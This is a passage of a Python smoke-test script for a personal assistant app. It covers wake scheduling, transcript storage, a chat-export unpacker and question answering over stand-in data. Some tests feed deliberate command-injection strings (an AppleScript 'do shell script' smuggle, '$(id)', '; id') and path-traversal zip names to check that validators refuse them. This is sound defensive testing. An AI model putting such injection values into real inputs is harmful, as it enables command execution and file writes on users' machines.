#!/usr/bin/env python3
"""The brain's smoke test: one second, no network, no model.

Runs at the top of the morning job (and before the night shift), so a bad
edit to the parser, the send boundary, or the data files is flagged the next
morning instead of rotting silently until someone audits. Every check here
exists because its absence once let a real bug live for weeks.

Read-only: parser cases run against temp files, boundary cases refuse before
any network call, and the live files are only ever read.

    python3 brain/tools/selftest.py        # prints a report, exit 1 on failure
"""

import importlib
import json
import os
import re
import sys
import tempfile
from collections import Counter
from datetime import date

HERE = os.path.dirname(os.path.abspath(__file__))
BRAIN = os.path.dirname(HERE)
sys.path.insert(0, HERE)

FAILURES = []
CHECKS = 0


def check(name, ok, detail=""):
    global CHECKS
    CHECKS += 1
    if not ok:
        FAILURES.append(f"{name}: {detail}" if detail else name)


def _schedule_checks(AR):
    """Schedule it and the server's daily sweeps (21 Dec, page-only C1).
    A throwaway home and a fake launchctl: nothing real is scheduled, no
    password prompt, no fingerprint, no model call."""
    import shutil
    import touchid as TID
    from datetime import datetime, timedelta
    # pmset's repeating schedule, read without a password.
    _txt = ("Repeating power events:\n  wakepoweron at 1:00AM every day\n"
            "  sleep at 11:30PM weekdays only\nScheduled power events:\n"
            " [0]  wake at 12/21/2026 08:00:00 by 'x'\n")
    check("schedule: pmset's repeating events are read, not the one-off ones",
          AR._repeats(_txt) == [("wakepoweron", "01:00", "every day"),
                                ("sleep", "23:30", "weekdays only")],
          repr(AR._repeats(_txt)))
    keep = {k: getattr(AR, k) for k in ("_pmset_sched", "_admin_pmset", "_save_cfg",
                                        "_cfg", "SCRIPT_ENV")}
    tkeep = {k: getattr(TID, k) for k in ("built", "confirm")}
    tmp = tempfile.mkdtemp(prefix="sched-test-")
    try:
        if sys.platform == "darwin":
            AR._cfg = lambda: {"night": {"wake": "02:00"}}
            states = []
            for t in (_txt, "Repeating power events:\n  wakepoweron at 2:00AM "
                      "every day\n", "Repeating power events:\n  wakepoweron at "
                      "4:55AM every day\n", "Scheduled power events:\n", None):
                AR._pmset_sched = lambda t=t: t
                states.append(AR.wake_state("01:00"))
            check("schedule: the wake is on, the brain's own to move, hers left "
                  "alone, free, or unread",
                  states == ["on", "offer", "other", "offer", None], repr(states))
            # Her own wake is never overwritten: no prompt is even shown.
            asked = []
            AR._admin_pmset = lambda at: asked.append(at) or True
            AR._pmset_sched = lambda: ("Repeating power events:\n  wakepoweron "
                                       "at 4:55AM every day\n")
            check("schedule: a repeating wake she set is left alone, unasked",
                  AR.wake("01:00") == "other" and not asked)
            # Her fingerprint, or nothing is scheduled.
            refused = []
            for b, c in ((False, True), (True, False)):
                TID.built = lambda name="brainconfirm", b=b: b
                TID.confirm = lambda reason, c=c: c
                try:
                    AR.schedule("morning")
                except ValueError as e:
                    refused.append(str(e))
            check("schedule: no helper refuses in plain words, no touch refuses",
                  len(refused) == 2 and refused[0] == TID.NOT_SET_UP
                  and "not confirmed" in refused[1], repr(refused))
            # With her touch: the setup scripts' own agents, in a fake home.
            fbin = os.path.join(tmp, "bin")
            os.makedirs(fbin)
            with open(os.path.join(fbin, "launchctl"), "w") as f:
                f.write("#!/bin/sh\nexit 0\n")
            os.chmod(os.path.join(fbin, "launchctl"), 0o755)
            AR.SCRIPT_ENV = dict(os.environ, HOME=tmp,
                                 PATH=fbin + os.pathsep + os.environ.get("PATH", ""))
            TID.built = lambda name="brainconfirm": True
            TID.confirm = lambda reason: True
            saved = []
            AR._save_cfg = lambda mut: saved.append(mut)
            AR._cfg = lambda: {}
            empty = ["Scheduled power events:\n"]
            AR._pmset_sched = lambda: empty[0]
            AR._admin_pmset = lambda at: (asked.append(at), empty.__setitem__(
                0, "Repeating power events:\n  wakeorpoweron at %d:%s%s every "
                   "day\n" % (int(at[:2]) % 12 or 12, at[3:],
                              "AM" if int(at[:2]) < 12 else "PM")))[0] or True
            m = AR.schedule("morning")
            n = AR.schedule("night")
            ags = os.path.join(tmp, "Library", "LaunchAgents")
            import plistlib
            with open(os.path.join(ags, "com.lifebrain.night.plist"), "rb") as f:
                np_ = plistlib.load(f)
            check("schedule: with her touch both agents are installed, the "
                  "night's running night.sh",
                  m.get("at") and os.path.exists(os.path.join(
                      ags, "com.lifebrain.morning.plist"))
                  and np_["ProgramArguments"][-1].endswith("brain/tools/night.sh"),
                  repr((m, n)))
            check("schedule: the night asks the Mac to wake once, and records it",
                  n.get("wake") == "on" and asked == [n.get("at")] and len(saved) == 1,
                  repr((n, asked, saved)))
            # A wake that fails after the install: the schedule stands and
            # the page hears "failed", never a 500 (21 Dec review).
            empty[0] = "Scheduled power events:\n"

            def _boom(at):
                raise ValueError("the wake wasn't set: timed out")
            AR._admin_pmset = _boom
            f = AR.schedule("night")
            check("schedule: a wake that fails after the install says failed, "
                  "the schedule done",
                  f.get("wake") == "failed" and f.get("at")
                  and os.path.exists(os.path.join(ags, "com.lifebrain.night.plist")),
                  repr(f))
        else:
            check("schedule: off a Mac it refuses",
                  _raises(lambda: AR.schedule("morning")))
    finally:
        for k, v in keep.items():
            setattr(AR, k, v)
        for k, v in tkeep.items():
            setattr(TID, k, v)
        shutil.rmtree(tmp, ignore_errors=True)
    # The page: Schedule it only where it can work.
    import tab_yours as TY
    gkeep = AR.groups
    try:
        for inst, want in ((False, True), (None, False), (True, False)):
            AR.groups = lambda cfg=None, inst=inst: [
                {"id": "morning", "title": "Every morning", "at": "07:00",
                 "installed": inst, "time_edit": "morning", "rows": []}]
            html = TY._auto_section({})
            check(f"schedule: the button shows when installed is {inst}: {want}",
                  ('data-autosched="morning"' in html) == want)
    finally:
        AR.groups = gkeep
    # The server's daily sweeps: once a day, never on top of the morning job.
    import serve as SV
    skeep, lkeep = SV.SWEEPS_STAMP, AR._last_morning
    try:
        with tempfile.TemporaryDirectory() as d:
            SV.SWEEPS_STAMP = os.path.join(d, "daily-sweeps")
            now = datetime(2026, 12, 21, 9, 0)
            AR._last_morning = lambda: ""
            fresh = SV._sweeps_due(now)
            with open(SV.SWEEPS_STAMP, "w") as f:
                f.write("2026-12-21\n")
            stamped = SV._sweeps_due(now)
            nextday = SV._sweeps_due(now + timedelta(hours=16))
            os.remove(SV.SWEEPS_STAMP)
            AR._last_morning = lambda: "2026-12-21 08:50"
            mid = SV._sweeps_due(now)
            AR._last_morning = lambda: "2026-12-21 07:00"
            done = SV._sweeps_due(now)
        check("sweeps: due once a day, past midnight again, not while the "
              "morning job runs them",
              (fresh, stamped, nextday, mid, done) == (True, False, True, False, True),
              repr((fresh, stamped, nextday, mid, done)))
        check("sweeps: the lesson tray and the stale facts, as morning.sh runs them",
              [a for _, a, _ in SV.SWEEPS] == [["lessons.py", "propose", "--if-due"],
                                              ["stale_facts.py"]])
        with open(os.path.join(HERE, "morning.sh"), encoding="utf-8") as f:
            check("sweeps: morning.sh stamps the day for the server",
                  "brain/.cache/daily-sweeps" in f.read())
    finally:
        SV.SWEEPS_STAMP, AR._last_morning = skeep, lkeep


def _night_at_checks(AR):
    """config night.at reaches an AppleScript run as root (the 21 Dec
    review's blocker): anything but a plain HH:MM is refused before a
    single process starts, and night_time() never hands one on."""
    import subprocess
    import night_config as NC
    bad = ['01:00" & do shell script "touch /tmp/x" & "', "01:00; id",
           "1:00:00", "24:00", "$(id)", "", None, 100]
    ran = []
    keep = (subprocess.run, AR._pmset_sched)
    subprocess.run = lambda *a, **k: ran.append(a) or None
    AR._pmset_sched = lambda: ran.append("sched") or "Scheduled power events:\n"
    try:
        refused = 0
        for at in bad:
            for fn in (AR._admin_pmset, AR.wake):
                try:
                    fn(at)
                except ValueError:
                    refused += 1
        check("night time: a quote or any non-time in `at` is refused by the "
              "wake, and nothing is run", refused == 2 * len(bad) and not ran,
              repr((refused, ran[:3])))
    finally:
        subprocess.run, AR._pmset_sched = keep
    check("night time: night_time() reads a planted value as the default",
          AR.night_time({"night": {"at": bad[0]}})[0] == "01:00"
          and AR.night_time({"night": {"at": "23:30"}})[0] == "23:30"
          and AR.night_time({"night": {"at": 130}})[0] == "01:00")
    check("night time: night_config keeps only a real time of day",
          [NC.clean_at(v) for v in ("1:05", "23:59", "99:99", "01:00 x", None)]
          == ["1:05", "23:59", "01:00", "01:00", "01:00"])


def _raises(fn):
    try:
        fn()
    except ValueError:
        return True
    return False


def _conversation_checks(S):
    """Her complaint (17 Dec): the chat "hides things". Steps past 40 were
    dropped, narration was cut at 400 and a long transcript lost her own
    messages. Run against a temp store with the ledger and the class-folder
    copy stubbed out."""
    import subprocess
    import threading
    import types
    import usage
    from datetime import datetime as _dt
    saved = (S.STORE, S.TRANSCRIPTS, S.LIVE_DIR, usage.record,
             sys.modules.get("toclass"))
    with tempfile.TemporaryDirectory() as td:
        try:
            S.STORE = os.path.join(td, "sessions.json")
            S.TRANSCRIPTS = os.path.join(td, "sessions")
            S.LIVE_DIR = os.path.join(S.TRANSCRIPTS, "live")
            os.makedirs(S.LIVE_DIR)
            usage.record = lambda *a, **k: None
            sys.modules["toclass"] = types.SimpleNamespace(sync=lambda: [])
            ids = ("20261217-000000-a", "20261217-000000-b", "20261217-000000-c")
            S._save({"convos": [{"id": c, "src": "t", "path": td, "files": {},
                                 "named": True} for c in ids], "hands": {}})
            # 65 steps, a 700-character narration ending in a colon, a NEXT block
            lines = []
            for i in range(65):
                content = ([{"type": "text", "text": "x" * 699 + ":"}]
                           if i == 10 else [])
                content.append({"type": "tool_use", "id": f"u{i}", "name": "Bash",
                                "input": {"command": f"echo {i}"}})
                lines.append({"type": "assistant", "message": {"content": content}})
                lines.append({"type": "user", "message": {"content": [
                    {"type": "tool_result", "tool_use_id": f"u{i}",
                     "content": f"out {i}", "is_error": i == 3}]}})
            lines.append({"type": "assistant", "message": {"content": [
                {"type": "text", "text": "Done.\n\nNEXT:\n- One\n- Two"}]}})
            lines.append({"type": "result", "usage": {}})
            log = os.path.join(S.LIVE_DIR, ids[0] + ".jsonl")
            with open(log, "w", encoding="utf-8") as f:
                f.write("\n".join(json.dumps(x) for x in lines) + "\n")
            p = subprocess.Popen(["true"])
            p.wait()
            S._live[ids[0]] = {"proc": None, "pid": p.pid, "steps": [],
                               "text": "", "started": _dt.now(), "stepcount": 0}
            S._pump(ids[0], {"pid": p.pid, "log": log, "asked": ""})
            t = S.transcript(ids[0])
            st = next(e for e in t if e.get("k") == "work")["steps"]
            ans = next(e for e in t if e.get("k") == "claude")
            check("conversation: a 65-step turn keeps all 65 steps", len(st) == 65,
                  str(len(st)))
            check("conversation: the newest 40 steps keep command and output, "
                  "older ones keep line, narration and failure",
                  all("d" in s and "out" in s for s in st[25:])
                  and not any("d" in s or "out" in s for s in st[:25])
                  and all(s.get("s") for s in st) and st[3].get("bad") is True)
            check("conversation: a 700-character narration is kept whole",
                  len(st[10].get("say", "")) == 700)
            check("conversation: an answer keeps its NEXT list, out of its text",
                  ans.get("next") == ["One", "Two"] and ans.get("t") == "Done.",
                  str(ans)[:120])
            # 450 events: her words and the answers all survive
            evs = []
            for i in range(90):
                evs += [{"k": "her", "t": f"q{i}"}, {"k": "claude", "t": f"a{i}"},
                        {"k": "note", "t": f"n{i}"},
                        {"k": "work", "label": "w", "steps": [
                            {"s": "Ran x", "d": "c", "out": "o", "say": "s"}]},
                        {"k": "work", "label": "w", "steps": [{"s": "Ran y"}]}]
            S._append_events(ids[1], evs)
            t = S.transcript(ids[1])
            work = [e for e in t if e["k"] == "work"]
            check("conversation: 450 events keep every message, answer and note",
                  len(t) == 450 and sum(e["k"] == "her" for e in t) == 90
                  and sum(e["k"] == "claude" for e in t) == 90, str(len(t)))
            check("conversation: past 400 events old steps lose only their detail",
                  "d" not in work[0]["steps"][0] and work[0]["steps"][0].get("say") == "s"
                  and "d" in work[-2]["steps"][0])
            # two writers at once
            def go(tag):
                for i in range(100):
                    S.add_events(ids[2], [{"k": "note", "t": f"{tag}{i}"}])
            th = [threading.Thread(target=go, args=(x,)) for x in "ab"]
            for x in th:
                x.start()
            for x in th:
                x.join()
            c = S._find(S._load(), ids[2])
            check("conversation: two writers adding 100 events each lose none",
                  len(S.transcript(ids[2])) == 200 and c.get("unread") is True
                  and bool(c.get("last")), str(len(S.transcript(ids[2]))))
        finally:
            S._live.pop("20261217-000000-a", None)
            S.STORE, S.TRANSCRIPTS, S.LIVE_DIR, usage.record = saved[:4]
            if saved[4] is None:
                sys.modules.pop("toclass", None)
            else:
                sys.modules["toclass"] = saved[4]


def _oldchats_checks():
    import zipfile
    import oldchats as OC
    import privacy as PV
    check("old chats: kept out of every run nobody watches",
          "brain/.old-chats/" in PV.FLOOR_PATHS)
    check("old chats: a member that climbs out, or is not needed, is skipped",
          all(OC.dest_of(n) is None for n in (
              "../conversations.json", "/etc/conversations.json",
              "C:/x/conversations.json", "a/b/c/conversations.json",
              "users.json", "projects/../../x.json", "__MACOSX/conversations.json",
              "conversations.txt"))
          and OC.dest_of("conversations.json") == "conversations.json"
          and OC.dest_of("data-2026/memories.json") == "memories.json"
          and OC.dest_of("projects/abc.json") == "projects/abc.json")
    saved = (OC.BRAIN, OC.FOLDER)
    with tempfile.TemporaryDirectory() as td:
        OC.BRAIN, OC.FOLDER = td, os.path.join(td, ".old-chats")
        try:
            conv = [{"name": "Plan the week", "created_at": "2025-03-01T10:00:00Z",
                     "chat_messages": [
                         {"sender": "human", "text": "help me plan my week"},
                         {"sender": "assistant", "text": "x" * 900}]}]
            zp = os.path.join(td, "export.zip")
            with zipfile.ZipFile(zp, "w") as z:
                z.writestr("conversations.json", json.dumps(conv))
                z.writestr("users.json", '{"email": "a@b.c"}')
                z.writestr("../evil.json", "{}")
                z.writestr("projects/p1.json", "{}")
            got = OC.unpack(zp)
            check("old chats: only the needed JSON is unpacked, inside the folder",
                  sorted(got["kept"]) == ["conversations.json", "projects/p1.json"]
                  and not os.path.exists(os.path.join(td, "evil.json"))
                  and not os.path.exists(os.path.join(OC.FOLDER, "users.json")),
                  str(got))
            st = OC.status()
            check("old chats: status sees the export", st["files"] == 2
                  and st["conversations"], str(st))
            r = OC.chunk()
            with open(os.path.join(OC.FOLDER, "chunks", "001.txt"), encoding="utf-8") as f:
                txt = f.read()
            check("old chats: chunks keep her words whole and cut the replies",
                  r["chunks"] == 1 and "ME: help me plan my week" in txt
                  and "x" * 900 not in txt, str(r))

            class _NoRead:
                def read(self, n=-1):
                    raise AssertionError("read past the cap")
            try:
                OC.receive(_NoRead(), OC.ZIP_CAP + 1, "conversations-000.zip")
                capped = False
            except ValueError:
                capped = True
            check("old chats: an upload over the cap is refused before reading", capped)
            gz = os.path.join(td, "gpt.zip")
            with zipfile.ZipFile(gz, "w") as z:
                z.writestr("conversations.json", '[{"title": "x", "mapping": {}}]')
            try:
                OC.unpack(gz)
                gpt = False
            except ValueError:
                gpt = True
            with open(os.path.join(OC.FOLDER, "conversations.json"), encoding="utf-8") as f:
                still = "chat_messages" in f.read()
            check("old chats: a ChatGPT export is refused and leaves the claude.ai one",
                  gpt and still)
            check("old chats: forget removes the folder", OC.forget()
                  and not os.path.exists(OC.FOLDER))
            out = os.path.join(td, "elsewhere")
            os.makedirs(out)
            os.symlink(out, OC.FOLDER)
            try:
                OC.unpack(zp)
                linked = False
            except ValueError:
                linked = True
            check("old chats: a link planted as the folder is refused",
                  linked and not os.listdir(out))
        finally:
            OC.BRAIN, OC.FOLDER = saved


def _answers_checks():
    """Named free answers (17 Dec): a project, a person, the cached calendar
    and the last mail check. Stand-in names; every reader is swapped, so no
    real file is opened and nothing can reach a model, Calendar or mail."""
    import time
    from datetime import timedelta
    import answers as AN
    import model as MM
    today = date.today()
    d3 = today + timedelta(days=3)
    wk = AN.DAYS[d3.weekday()].lower()
    ws_text = (
        "## Orchard Keeper\n- **Status:** Moving\n- **Ball:** Them — Wren\n"
        "- **Since:** " + (today - timedelta(days=9)).isoformat() + "\n"
        "- **Area:** Business\n- **Touched:** "
        + (today - timedelta(days=2)).isoformat() + "\n"
        "- **Due:** " + (today + timedelta(days=20)).isoformat() + "\n"
        "- **Next:** Send Wren the cider labels\n"
        "- [ ] Late task (due " + (today + timedelta(days=9)).isoformat() + ")\n"
        "- [ ] Soon task (due " + (today + timedelta(days=2)).isoformat() + ")\n"
        "- [ ] Undated task\n- [ ] Fourth task (due "
        + (today + timedelta(days=30)).isoformat() + ")\n"
        "\n## Quiet Harbour\n- **Status:** Parked\n- **Ball:** Me\n"
        "- **Area:** Personal\n- **Next:** Nothing yet\n")
    people_text = (
        "## Zelda Quill\n- **Circle:** Network\n- **Role:** Baker\n"
        "- **Company:** Rye Co\n- **Last:** "
        + (today - timedelta(days=12)).isoformat() + "\n- **Ball:** me\n"
        "- **Reach:** WhatsApp +33 6 12 34 56 78\n- **Birthday:** 03-14\n"
        "- [ ] send her the recipe\n\n"
        "## Zelda Brandt\n- **Circle:** Network\n- **Last:** "
        + (today - timedelta(days=40)).isoformat() + "\n- **Ball:** nobody\n"
        "\n## Bram Torvald\n- **Circle:** Network\n- **Last:** "
        + (today - timedelta(days=3)).isoformat() + "\n- **Ball:** nobody\n")
    saved = (AN._workstreams, AN._people, AN._cal_entries, AN._mail_state,
             AN._cfg)
    with tempfile.TemporaryDirectory() as td:
        try:
            pp = os.path.join(td, "people.md")
            open(pp, "w", encoding="utf-8").write(people_text)
            ppl = MM._load_people(pp, today)
            wss = MM.parse(ws_text)
            at = time.time()
            ev = [(f"{d3.isoformat()} 10:00", "Dentist visit"),
                  (f"{d3.isoformat()} 14:00", "Pottery class")]
            AN._workstreams = lambda: wss
            AN._people = lambda: ppl
            AN._cal_entries = lambda: [{"at": at, "days": 15, "events": ev,
                                        "err": "", "mins": {}}]
            AN._mail_state = lambda: None
            AN._cfg = lambda: {"calendar": True,
                               "email": {"read": {"on": True}}}
            ph = re.compile(r"\+?\d[\d\s().\-]{7,}\d")

            o = AN.answer("orchard keeper", strict=True) or ""
            check("answers: a bare project name answers under strict",
                  "Status: Moving" in o and "Ball: Them" in o
                  and "cider labels" in o, o[:120])
            lines = [x for x in o.splitlines() if x.startswith("- ")]
            check("answers: a project lists three tasks, nearest date first",
                  len(lines) == 3 and "Soon task" in lines[0]
                  and "Late task" in lines[1] and "Fourth" in lines[2], str(lines))
            check("answers: a project card is phone-shaped",
                  len(o.splitlines()) <= 15 and "**" not in o)
            check("answers: where is <project> beats the 'where' route",
                  "Status:" in (AN.answer("where is orchard keeper") or ""))
            check("answers: 'projects' lists the live ones by area",
                  "Orchard Keeper" in (AN.answer("projects") or "")
                  and "Quiet Harbour" not in (AN.answer("projects") or ""))
            check("answers: call <person> tomorrow stays a task under strict",
                  AN.answer("call bram tomorrow", strict=True) is None
                  and AN.answer("call bram", strict=True) is None)
            check("answers: an unknown name returns None",
                  AN.answer("nobodyknown", strict=True) is None
                  and AN.answer("when did i last see nobodyknown") is None)
            o = AN.answer("when did I last talk to Bram") or ""
            check("answers: a person question gives the last contact",
                  "Bram Torvald" in o and "3 days ago" in o, o[:100])
            o = AN.answer("what about zelda quill") or ""
            check("answers: a person card shows owed, promise, birthday, reach",
                  "owe them a reply" in o and "recipe" in o and "Birthday: 14 Mar" in o
                  and "WhatsApp" in o, o[:200])
            check("answers: a person card holds no phone number",
                  not ph.search(o), o[:200])
            o = AN.answer("zelda") or ""
            check("answers: two people sharing a name get one line each",
                  "Quill" in o and "Brandt" in o and len(o.splitlines()) == 2, o)

            o = AN.answer(f"what's on {wk}") or ""
            check("answers: a weekday reads the cache and names its age",
                  "Dentist visit" in o and "calendar as of" in o, o[:150])
            o = AN.answer(f"am I free {wk} at 14:30") or ""
            check("answers: am I free at a time sees an overlap",
                  "Not free" in o and "Pottery" in o, o[:150])
            o = AN.answer(f"am I free {wk} at 12:00") or ""
            check("answers: am I free at a free time says free",
                  o.startswith("Free at 12:00"), o[:100])
            far = (today + timedelta(days=40)).isoformat()
            o = AN.answer(f"what's on {far}") or ""
            check("answers: a day outside the cache says so, not 'nothing'",
                  "does not cover" in o and "nothing on the calendar" not in o, o[:150])
            o = AN.answer("when is pottery") or ""
            check("answers: when is <word> searches the event titles",
                  "Pottery class" in o and "calendar as of" in o, o[:120])
            AN._cal_entries = lambda: [{"at": at, "days": 15, "events": [],
                                        "err": "timed out", "mins": {}}]
            check("answers: a failed read is never an empty day",
                  "no saved calendar" in (AN.answer(f"what's on {wk}") or ""))
            check("answers: 'where' inside a longer question is not 'where am I'",
                  AN.answer("where is the lease for the flat?") is None
                  and AN.answer("is the parcel here yet?") is None
                  and AN.source("where am i") and AN.source("where")
                  and AN.source("where?") and AN.source("what should i do next?"))
            check("answers: a person's line is a name and a date on the phone",
                  AN._person_line("  - A Friend  (Close, every fortnightly, "
                                  "last 2024-09-23, Somewhere)")
                  == "- A Friend, last 23 Sep 2024"
                  and AN._person_line("  - Someone  (Friends, every no rhythm "
                                      "set, last never)") == "- Someone, no last date")
            pick = lambda t: AN._route_pick(AN._norm(t), False)[0]  # noqa: E731
            check("answers: a route word inside a question about something else is not the route",
                  pick("what changed in the app repo today? give me the last "
                       "five commits") is None
                  and pick("what did the speaker say about pricing in class?") is None
                  and pick("what do i still have to do today?") is AN.r_today
                  and pick("how is my week looking?") is AN.r_week
                  and pick("what's for dinner tonight?") is AN.r_cooking
                  and pick("what's late?") is AN.r_overdue)
            AN._cal_entries = lambda: [{"at": at, "days": 15, "events": [],
                                        "err": "", "mins": {}}]
            o = AN.answer(f"what's on {wk}") or ""
            check("answers: a read with no events at all is not a free day",
                  "will not guess" in o and "nothing on the calendar" not in o,
                  o[:160])
            o = AN.answer(f"am I free {wk} at 12:00") or ""
            check("answers: nor does it say she is free at a time",
                  "will not guess" in o and not o.startswith("Free"), o[:160])
            AN._cal_entries = lambda: [
                {"at": at, "days": 7, "events": [], "err": "", "mins": {}},
                {"at": at - 3600, "days": 62, "err": "", "mins": {},
                 "events": [((today + timedelta(days=30)).isoformat()
                             + " 10:00", "Pottery class")]}]
            o = AN.answer(f"what's on {wk}") or ""
            check("answers: an empty read gives way to a wider one that has events",
                  "nothing on the calendar" in o and "calendar as of" in o, o[:160])
            # The newest read has events but covers three days; an older,
            # empty one covers the day asked: its age is the one named.
            older = at - 86400
            AN._cal_entries = lambda: [
                {"at": at, "days": 3, "err": "", "mins": {},
                 "events": [(today.isoformat() + " 10:00", "Pottery class")]},
                {"at": older, "days": 15, "events": [], "err": "", "mins": {}}]
            d5 = (today + timedelta(days=5)).isoformat()
            o = AN.answer(f"what's on {d5}") or ""
            check("answers: a day only an empty read covers names that read's age",
                  "will not guess" in o and f"({AN._age(older)[15:]})" in o, o[:200])
            AN._cal_entries = lambda: [{"at": at, "days": 15, "events": [],
                                        "err": "timed out", "mins": {}}]

            o = AN.answer("who emailed me") or ""
            check("answers: mail with no file says the check has not run",
                  "has not run" in o, o)
            AN._mail_state = lambda: {"checked": datetime_iso(at),
                                      "owed": ["Zelda Quill"], "days": 14,
                                      "scanned": 40, "problems": []}
            o = AN.answer("who emailed me") or ""
            check("answers: mail lists the owed names and the check time",
                  "Zelda Quill" in o and "last mail check" in o, o)
            check("answers: a task about mail stays a task under strict",
                  AN.answer("email bram about the lease", strict=True) is None)

            check("answers: source() labels an old route",
                  AN.source("tomorrow", True) == AN.SOURCES["r_tomorrow"])
            check("answers: source() labels the new routes",
                  AN.source("orchard keeper", True) == AN.SOURCES["r_project"]
                  and AN.source("when did I last talk to bram")
                  == AN.SOURCES["r_person"]
                  and AN.source("who emailed me") == AN.SOURCES["r_mail"]
                  and AN.source(f"what's on {wk}") == AN.SOURCES["r_calendar"])
            check("answers: source() is empty when nothing would answer",
                  AN.source("nobodyknown", True) == "")

            # -- the review's blockers: notes are filed, not answered
            strict_notes = [
                "orchard keeper invoice", "fix orchard keeper",
                "zelda quill birthday", "reply zelda quill",
                "appeler zelda quill", "zelda quill samedi", "bram",
                f"schedule dentist {wk}", f"add to calendar: dentist {wk}",
                f"free {wk} to see zelda quill",
                f"agenda for orchard keeper meeting {wk}",
                f"am i free {wk} to see bram"]
            got = [m for m in strict_notes
                   if AN.answer(m, strict=True) is not None]
            check("answers: B1/B2 notes are filed, not answered (strict)",
                  not got, str(got))
            check("answers: strict allows status/update on a project",
                  "Status:" in (AN.answer("orchard keeper status", strict=True)
                                or ""))
            check("answers: strict bare full person name answers, one word does not",
                  AN.answer("zelda quill", strict=True) is not None
                  and AN.answer("bram", strict=True) is None)
            loose_tasks = [
                "remind me to call zelda quill", "please send bram the deck",
                "give zelda quill the keys", "call bram?",
                "what time is bram coming", "how much is the orchard keeper quote",
                "what did zelda quill say about the oven", "is the house ready?",
                f"what's on {wk} and send bram the notes",
                "can you book the dentist for bram", "dis a bram de venir",
                f"what's on {wk} for zelda quill's party?"]
            got = [m for m in loose_tasks if AN.answer(m) is not None]
            check("answers: B3 requests and unanswerable questions are not answered",
                  not got, str(got))
            check("answers: B3 positive lookup forms answer",
                  all(AN.answer(m) for m in (
                      "how is orchard keeper going", "what about bram torvald",
                      "who is zelda quill", "do i owe zelda quill a reply",
                      "when did i last see bram torvald", "bram torvald?")))
            AN._people = lambda: ppl + MM._load_people(
                _write(td, "q.md", "## June Mark\n- **Circle:** Network\n"
                       "- **Last:** " + today.isoformat() + "\n"), today)
            check("answers: a month or common word alone is not a name",
                  AN.answer("how is june") is None
                  and AN.answer("how is mark") is None
                  and AN.answer("how is june mark") is not None)
            AN._people = lambda: ppl + MM._load_people(
                _write(td, "k.md", "## Papa\n- **Circle:** Family\n"
                       "- **Last:** " + (today - timedelta(days=2)).isoformat()
                       + "\n"), today)
            o = AN.answer("when did I last talk to papa") or ""
            check("answers: a parent filed under the family word is found",
                  "Papa" in o and "2 days ago" in o, o[:120])
            check("answers: a task about a parent is still a task",
                  AN.answer("call papa about the lease") is None
                  and AN.answer("papa", strict=True) is None
                  and AN.answer("call papa tomorrow", strict=True) is None)
            AN._people = lambda: ppl
            # -- M1 off means off
            AN._cfg = lambda: {"email": {"read": {"on": True}}}
            check("answers: calendar switched off reads nothing",
                  "no saved calendar" in (AN.answer(f"what's on {wk}") or ""))
            # -- M2 mail that read nothing is never "nobody"
            AN._cfg = lambda: {"calendar": True,
                               "email": {"read": {"on": True}}}
            AN._mail_state = lambda: {"checked": datetime_iso(at), "owed": [],
                                      "scanned": 0, "problems": []}
            o = AN.answer("who emailed me") or ""
            check("answers: a mail check that scanned 0 never says nobody",
                  "read no mail" in o and "Nobody" not in o, o)
            AN._mail_state = lambda: {"checked": datetime_iso(at), "owed": [],
                                      "scanned": 9, "problems": ["login"]}
            o = AN.answer("who emailed me") or ""
            check("answers: a mail check with a problem says so",
                  "problem" in o and "Nobody" not in o, o)
            AN._cfg = lambda: {"calendar": True}
            check("answers: mail reading off says so",
                  "switched off" in (AN.answer("who emailed me") or ""))
            check("answers: who is waiting on a reply by email reaches mail",
                  AN.source("who is waiting on a reply by email")
                  == AN.SOURCES["r_mail"])
            AN._cfg = lambda: {"calendar": True,
                               "email": {"read": {"on": True}}}
            # -- M3 and the minors: no address, link, money or dash
            ppl2 = MM._load_people(_write(
                td, "r.md", "## Wanda Reed\n- **Circle:** Network\n"
                "- **Last:** " + today.isoformat() + "\n"
                "- **Reach:** mail wanda@example.org or https://x.example/w\n"
                "- **Role:** Owes 500 \u20ac tax\n"), today)
            AN._people = lambda: ppl2
            o = AN.answer("who is wanda reed") or ""
            check("answers: no email address, link or money in a card",
                  "@" not in o and "http" not in o and "\u20ac" not in o
                  and "tax" not in o.lower() and "Wanda Reed" in o, o)
            check("answers: no em or en dash in any answer",
                  "\u2014" not in (AN.answer("who is wanda reed") or "")
                  and "\u2014" not in (AN.answer("overdue") or "")
                  and "\u2013" not in (AN.answer("projects") or ""))
            AN._people = lambda: ppl
            wide = MM.parse("\n".join(
                f"## Plot {chr(65 + i)}\n- **Status:** Moving\n- **Area:** Area{i % 4}\n"
                for i in range(20)))
            AN._workstreams = lambda: wide
            o = AN.answer("projects") or ""
            check("answers: projects stays within 15 lines with 'and N more'",
                  len(o.splitlines()) <= 15 and "more on the page" in o, o)
            AN._workstreams = lambda: wss
            check("answers: at 3 means 3 pm",
                  AN._parse_time("free friday at 3") == 15 * 60)

            def _boom():
                raise OSError("people.md")
            AN._people = _boom
            check("answers: a broken people file does not silence projects",
                  "Status:" in (AN.answer("orchard keeper") or ""))
            AN._people = lambda: ppl
            o = AN.answer("when is zelda quill's birthday") or ""
            check("answers: when is <person>'s birthday gives the card only",
                  "Nothing called" not in o and "Birthday" in o, o)
            AN._cal_entries = lambda: [{"at": at, "days": 15, "events": ev,
                                        "err": "", "mins": {}}]
            check("answers: when is <word> matches whole words",
                  AN.answer("when is pott") is None)
            AN._workstreams = _boom
            check("answers: a broken lookup returns None, never an error text",
                  AN.answer("overdue") is None)
            AN._workstreams = lambda: wss
        finally:
            (AN._workstreams, AN._people, AN._cal_entries, AN._mail_state,
             AN._cfg) = saved


def _write(td, name, text):
    path = os.path.join(td, name)
    open(path, "w", encoding="utf-8").write(text)
    return path


def datetime_iso(ts):
    from datetime import datetime
    return datetime.fromtimestamp(ts).isoformat(timespec="seconds")

QWS = """# Workstreams

## Test front

- **Status:** Moving
- **Ball:** Me
- **Area:** Personal
- **Since:** 2026-08-01
- **Touched:** 2026-08-02
- **Next:** Call the bank

- [ ] Call the bank about the card
- [ ] Book the dentist (due 2026-12-20)
- [x] Pay the rent
- [x] Send the old form (dropped 2026-12-13)
  - Cleared by the brain on 13 Dec: its day was 9 days ago.

## Other front

- **Status:** Moving
- **Touched:** 2026-12-01

- [ ] Something else entirely
"""


def _question_checks(serve):
    """questions.py (17 Dec plan, units 1.1, 1.5, 1.6): every kind applies in
    code and its Undo puts every file back byte for byte; the door refuses a
    question without a why and a repeat, and admits three a day. A temp brain;
    serve's tick path is pointed at it, and nothing rebuilds or runs."""
    import questions as Q
    import sweep as SW
    from datetime import timedelta
